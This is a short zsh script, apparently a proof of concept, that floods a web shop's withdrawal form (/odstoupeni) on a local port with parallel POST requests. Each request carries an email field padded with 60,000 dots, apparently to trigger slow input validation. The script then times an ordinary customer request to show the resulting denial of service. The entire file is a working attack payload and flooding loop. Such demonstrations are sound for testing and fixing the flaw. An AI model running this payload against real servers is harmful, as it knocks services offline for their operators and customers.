#!/bin/zsh
# usage: roo1-flood.sh <port> <parallel attack requests>
PORT=$1; K=$2
DOTS=$(printf '.%.0s' $(seq 1 60000))
BODY="order_number=1&name=xx&email=a%40${DOTS}%40"
for i in $(seq 1 $K); do
  curl -s -o /dev/null -w "attack $i POST /odstoupeni status=%{http_code} time_total=%{time_total}s\n" -X POST http://127.0.0.1:$PORT/odstoupeni -H 'Content-Type: application/x-www-form-urlencoded' --data "$BODY" &
done
perl -MTime::HiRes=sleep -e 'sleep 0.3'
curl -s -o /dev/null -w 'customer GET / (sent 0.3s after the attacks) status=%{http_code} time_total=%{time_total}s\n' http://127.0.0.1:$PORT/
wait
